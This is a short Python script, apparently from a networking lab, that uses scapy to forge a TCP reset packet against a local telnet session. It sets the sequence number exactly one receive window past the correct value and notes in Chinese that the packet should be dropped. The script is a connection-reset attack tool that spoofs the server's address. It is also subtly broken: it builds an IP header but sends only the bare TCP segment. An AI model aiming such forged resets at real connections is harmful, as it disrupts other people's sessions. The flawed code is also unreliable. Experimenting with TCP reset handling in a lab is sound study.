from scapy.all import *

target_ip = "127.0.0.1"
target_port = 23
client_ip = "127.0.0.1"
client_port = 31004     
correct_seq = 177        
window_size = 65519      

print("="*50)
print(f"服务器: {target_ip}:{target_port}")
print(f"客户端: {client_ip}:{client_port}")
print(f"正确序列号: {correct_seq}")
print(f"窗口大小: {window_size}")
print("="*50)

# 情况2：差值 = 窗口大小
seq_attack = correct_seq + window_size
print(f"\n发送 RST 包，序列号 = {seq_attack}")
print(f"差值 = {seq_attack - correct_seq}，等于窗口大小 {window_size}")
print(f"有效范围是 [{correct_seq}, {correct_seq + window_size})")
print(f"序列号 {seq_attack} 刚好在边界上（不包含），应被丢弃")

ip = IP(src=target_ip, dst=client_ip)
rst_pkt = TCP(sport=target_port, dport=client_port, flags="R", seq=seq_attack)
send(rst_pkt, verbose=True)
print("\nRST 包已发送！")